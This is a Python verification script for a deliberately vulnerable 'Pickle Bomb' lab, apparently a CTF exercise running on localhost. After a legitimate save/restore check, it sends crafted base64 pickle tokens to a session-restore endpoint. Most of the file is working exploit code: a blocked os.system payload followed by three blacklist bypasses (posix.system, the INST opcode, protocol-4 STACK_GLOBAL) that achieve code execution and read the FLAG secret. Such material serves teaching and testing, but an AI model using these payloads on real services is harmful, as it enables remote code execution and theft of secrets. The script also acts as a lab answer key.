"""End-to-end verification of the Pickle Bomb lab (run against a live instance)."""
import base64
import json
import pickle
import pickletools
import urllib.request

BASE = "http://127.0.0.1:5000"


def post(path, obj):
    req = urllib.request.Request(
        BASE + path,
        data=json.dumps(obj).encode(),
        headers={"Content-Type": "application/json"},
    )
    try:
        with urllib.request.urlopen(req) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read())


def b64(raw):
    return base64.b64encode(raw).decode()


print("=" * 70)
print("1. Legitimate save -> restore (feature works normally)")
code, data = post("/api/session/save", {"theme": "dark"})
token = data["token"]
print("   saved token:", token[:48], "...")
code, data = post("/api/session/restore", {"token": token})
print("   restore:", code, data["message"])
assert code == 200 and data["status"] == "ok"

print("=" * 70)
print("2. Canonical hand-crafted payload (cos\\nsystem) -> should be BLOCKED")
# The payload every tutorial teaches: GLOBAL 'os' 'system'. Rendered literally
# it starts b'cos', which is exactly what the naive blacklist rejects.
raw = b"cos\nsystem\n(S'id'\ntR."
print("   contains b'cos'? ", b"cos" in raw, "  stream:", raw)
code, data = post("/api/session/restore", {"token": b64(raw)})
print("   ->", code, data.get("message"), data.get("detail", ""))
assert code == 403

print("=" * 70)
print("3. BYPASS A — GLOBAL opcode with posix.system instead of os.system")
# posix.system IS os.system on Linux, but renders as b'cposix' (no 'cos').
raw = b"cposix\nsystem\n(S'id'\ntR."
print("   contains b'cos'? ", b"cos" in raw, "  stream:", raw)
code, data = post("/api/session/restore", {"token": b64(raw)})
print("   ->", code, data.get("message", data.get("state")))
assert code == 200

print("=" * 70)
print("4. BYPASS B — INST opcode (b'ios'), reads the FLAG env var via RCE")
# INST: i<module>\n<callable>\n  then calls callable(*stack_args).
# We call os.getenv('FLAG') and get the value echoed back in the response.
raw = b"(S'FLAG'\nios\ngetenv\n."
print("   contains b'cos'? ", b"cos" in raw, "  stream:", raw)
code, data = post("/api/session/restore", {"token": b64(raw)})
print("   -> restored state (exfiltrated flag):", data.get("state"))
assert code == 200 and "CMC{" in str(data.get("state"))

print("=" * 70)
print("5. BYPASS C — protocol-4 STACK_GLOBAL (\\x93), flag read via RCE")
# STACK_GLOBAL (introduced in protocol 4) pushes module + name as separate
# BINUNICODE strings, so 'os' is never adjacent to the GLOBAL marker — no 'cos'.


class Proto4:
    def __reduce__(self):
        import os
        return (os.getenv, ("FLAG",))


raw = pickle.dumps(Proto4(), protocol=4)
print("   contains b'cos'? ", b"cos" in raw)
print("   opcodes:")
pickletools.dis(raw)
code, data = post("/api/session/restore", {"token": b64(raw)})
print("   -> restored state (exfiltrated flag):", data.get("state"))
assert code == 200 and "CMC{" in str(data.get("state"))

print("=" * 70)
print("ALL CHECKS PASSED ✔  — blacklist blocks the textbook payload,")
print("all three bypass paths achieve RCE and retrieve the flag.")
